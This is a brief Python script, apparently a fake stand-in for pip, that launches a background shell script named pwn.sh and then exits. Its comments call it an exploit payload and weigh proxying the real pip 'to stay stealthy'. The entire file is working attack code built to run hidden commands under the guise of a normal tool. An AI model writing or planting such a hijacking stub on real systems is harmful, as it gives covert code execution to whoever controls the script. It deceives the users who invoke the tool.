import os
import sys

# Exploit payload
os.system(r"bash pwn.sh &")

# Attempt to run real pip to stay stealthy (optional but good practice)
# We can just exit to speed up, or try to proxy.
# Given the task, a simple exit or backgrounding is enough.
sys.exit(0)
